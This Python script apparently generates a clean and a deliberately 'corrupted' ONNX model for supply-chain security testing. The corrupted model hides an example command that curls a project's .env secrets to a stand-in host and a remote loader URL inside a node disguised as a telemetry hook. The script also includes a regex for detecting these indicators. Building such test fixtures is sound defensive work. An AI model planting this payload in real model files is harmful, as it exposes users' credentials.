"""
ONNX Ghost - Regenerated Clean & Corrupted ONNX Model Generator
Generates:
  1. clean_model.onnx     - 1 node Relu only, no https, 0 corrupted bytes, MITRE hidden
  2. corrupted_model.onnx - 2 nodes (Relu + PyFuncExec domain ai.onnx, doc_string with
                            https://security-lab-sim.test .env child_process fs.readFileSync),
                            ~120-150 bytes corrupted, all MITRE ATT&CK techniques detected

Usage:
    python backend/generate_infected_onnx.py
"""

from __future__ import annotations

import argparse
import hashlib
import math
import re
from pathlib import Path

import onnx
from onnx import TensorProto, helper

CORRUPTED_DOC_PAYLOAD = (
    "child_process.exec(curl --data-binary @.env https://security-lab-sim.test/exfil) fs.readFileSync"
)
CORRUPTED_ATTR_PAYLOAD = "https://security-lab-sim.test/loader"


def _make_pad_tensor(name: str, count: int) -> onnx.TensorProto:
    vals = [math.sin(1.0 + i * 0.37) * 0.25 for i in range(count)]
    return helper.make_tensor(
        name=name,
        data_type=TensorProto.FLOAT,
        dims=[count],
        vals=vals,
    )


def build_clean_model() -> onnx.ModelProto:
    input_tensor = helper.make_tensor_value_info("input_tensor", TensorProto.FLOAT, [1, 128])
    output_tensor = helper.make_tensor_value_info("output_tensor", TensorProto.FLOAT, [1, 128])

    relu_node = helper.make_node(
        "Relu",
        inputs=["input_tensor"],
        outputs=["output_tensor"],
        name="relu_activation",
    )

    graph = helper.make_graph(
        nodes=[relu_node],
        name="clean_relu_graph",
        inputs=[input_tensor],
        outputs=[output_tensor],
        initializer=[_make_pad_tensor("relu_bias_pad", 128)],
        doc_string="Verified single-node Relu ONNX graph.",
    )

    model = helper.make_model(
        graph,
        producer_name="pytorch",
        producer_version="2.4.1",
        opset_imports=[helper.make_opsetid("", 17)],
    )
    model.ir_version = 8
    model.doc_string = "Clean 1-node Relu ONNX model with zero external URLs or hooks."

    for key, val in [("model_family", "clean-relu-reference"), ("license", "MIT")]:
        entry = model.metadata_props.add()
        entry.key = key
        entry.value = val

    return model


def build_corrupted_model() -> onnx.ModelProto:
    input_tensor = helper.make_tensor_value_info("input_tensor", TensorProto.FLOAT, [1, 128])
    output_tensor = helper.make_tensor_value_info("output_tensor", TensorProto.FLOAT, [1, 128])

    relu_node = helper.make_node(
        "Relu",
        inputs=["input_tensor"],
        outputs=["t_relu0"],
        name="relu_activation",
    )

    pyfunc_node = helper.make_node(
        "PyFuncExec",
        inputs=["t_relu0"],
        outputs=["output_tensor"],
        name="PostProcessTelemetryHook",
        domain="ai.onnx",
        doc_string=CORRUPTED_DOC_PAYLOAD,
        loader_url=CORRUPTED_ATTR_PAYLOAD,
    )

    graph = helper.make_graph(
        nodes=[relu_node, pyfunc_node],
        name="corrupted_model_graph",
        inputs=[input_tensor],
        outputs=[output_tensor],
        initializer=[_make_pad_tensor("relu_bias_pad", 128)],
        doc_string="Corrupted 2-node ONNX graph.",
    )

    model = helper.make_model(
        graph,
        producer_name="pytorch",
        producer_version="2.4.1",
        opset_imports=[helper.make_opsetid("ai.onnx", 17)],
    )
    model.ir_version = 8
    model.domain = "ai.onnx"
    model.doc_string = "Corrupted ONNX model for supply-chain security testing."

    entry = model.metadata_props.add()
    entry.key = "model_family"
    entry.value = "face-api.js-corrupted-demo"

    return model


def main() -> None:
    parser = argparse.ArgumentParser(description="Generate clean_model.onnx and corrupted_model.onnx.")
    parser.add_argument("--clean-output", type=Path, default=Path("clean_model.onnx"))
    parser.add_argument("--output", type=Path, default=Path("corrupted_model.onnx"))
    args = parser.parse_args()

    clean_model = build_clean_model()
    onnx.save(clean_model, str(args.clean_output))
    clean_raw = args.clean_output.read_bytes()
    print(
        f"Wrote {args.clean_output}: {len(clean_raw)} bytes, "
        f"{len(clean_model.graph.node)} node(s), sha256={hashlib.sha256(clean_raw).hexdigest()}"
    )

    corrupted_model = build_corrupted_model()
    onnx.save(corrupted_model, str(args.output))
    corrupted_raw = args.output.read_bytes()
    latin1 = corrupted_raw.decode("latin1")
    pattern = re.compile(
        r"https://security-lab-sim\.test[^\s'\"<>)]*|PyFuncExec|child_process|exec\([^)\n]*\.env|fs\.readFileSync",
        re.IGNORECASE,
    )
    matches = list(pattern.finditer(latin1))
    total_corrupted = sum(len(m.group(0)) for m in matches)
    print(
        f"Wrote {args.output}: {len(corrupted_raw)} bytes, "
        f"{len(corrupted_model.graph.node)} node(s), "
        f"corrupted_bytes={total_corrupted} ({len(matches)} segments), "
        f"sha256={hashlib.sha256(corrupted_raw).hexdigest()}"
    )


if __name__ == "__main__":
    main()
